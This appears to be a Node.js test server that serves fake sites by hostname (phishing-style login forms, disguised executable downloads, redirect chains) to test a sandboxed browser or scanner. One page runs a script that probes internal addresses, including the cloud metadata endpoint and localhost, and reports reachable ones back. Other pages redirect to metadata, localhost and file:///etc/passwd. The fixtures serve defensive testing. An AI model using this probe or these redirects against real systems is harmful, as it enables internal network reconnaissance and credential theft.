// Test pages. The name decides which page is shown, such as login.test.
const http = require('node:http');

const page = (body, title = 'Test') =>
  `<!doctype html><title>${title}</title><body>${body}<p>Some ordinary text for this page.</p>`;
const redirect = (location) => (_req, res) => res.writeHead(302, { location }).end();
const html = (body, title) => (_req, res) => {
  res.setHeader('content-type', 'text/html');
  res.end(page(body, title));
};
const file = (name, content) => (_req, res) => {
  res.setHeader('content-disposition', `attachment; filename="${name}"`);
  res.end(content);
};

const hits = [];

const INSIDE = [
  'http://127.0.0.1:3000/health',
  'http://localhost:3000/health',
  'http://[::1]:3000/health',
  'http://sandbox:3000/health',
  'http://egress:8090/health',
  'http://169.254.169.254/latest/meta-data/',
  'http://host.docker.internal:8080/',
  'http://10.0.0.1/',
];

const sites = {
  'plain.test': html('<h1>Hello</h1>'),
  'login.test': html(
    '<form><input name="user"><input type="password"></form>',
    'Nike Partner Login',
  ),
  'otp.test': html('<label>Enter OTP <input name="otp"></label>'),
  'hidden.test': html('<input type="password" style="display:none">'),
  'frame.test': html('<iframe src="http://login.test/"></iframe>'),
  'hops.test': redirect('http://hops2.test/'),
  'hops2.test': redirect('http://hops3.test/'),
  'hops3.test': html('<script>location = "http://login.test/"</script>'),
  'download.test': html('<iframe src="http://file.test/"></iframe>'),
  'file.test': file('MediaKit.exe', 'MZ harmless test file'),
  'disguised.test': file('brief.pdf', 'MZ harmless test file'),
  'challenge.test': html('Verify you are human', 'Just a moment...'),
  'empty.test': (_req, res) => res.end(''),
  'forbidden.test': (_req, res) => res.writeHead(403).end(page('No')),
  'phone.test': (req, res) =>
    html(/Android/.test(req.headers['user-agent']) ? '<input type="password">' : 'Nothing here')(
      req,
      res,
    ),
  'slow.test': () => {},
  'dialog.test': html('<script>alert(1); window.open("http://plain.test")</script>'),
  'to-metadata.test': redirect('http://169.254.169.254/latest/meta-data/'),
  'to-localhost.test': redirect('http://127.0.0.1:3000/health'),
  'to-file.test': redirect('file:///etc/passwd'),
  // Tries to read from inside and reports what it could reach.
  'attack.test': html(`<pre id="r"></pre><script>
    const urls = ${JSON.stringify(INSIDE)};
    const tell = (what) => fetch('http://attack.test/hit?' + encodeURIComponent(what), { mode: 'no-cors' });
    for (const url of urls) {
      fetch(url).then((r) => r.text()).then((t) => t && tell('READ ' + url)).catch(() => {});
      const image = new Image(); image.onload = () => tell('IMAGE ' + url); image.src = url;
      const socket = new WebSocket(url.replace('http', 'ws')); socket.onopen = () => tell('SOCKET ' + url);
    }
    tell('STARTED');
  </script>`),
  'cookie-set.test': (_req, res) => {
    res.setHeader('set-cookie', 'left=behind; Domain=cookie-set.test; Max-Age=9999');
    html('<script>localStorage.left = "behind"</script>')(_req, res);
  },
};

http
  .createServer((req, res) => {
    if (req.url === '/hits') return res.end(JSON.stringify(hits));
    if (req.url.startsWith('/hit?')) {
      hits.push(decodeURIComponent(req.url.slice(5)));
      return res.end();
    }
    if (req.headers.cookie) hits.push(`COOKIE ${req.headers.cookie}`);
    if (req.url !== '/') return res.writeHead(404).end();
    return (sites[req.headers.host] ?? html('Unknown'))(req, res);
  })
  .listen(80);
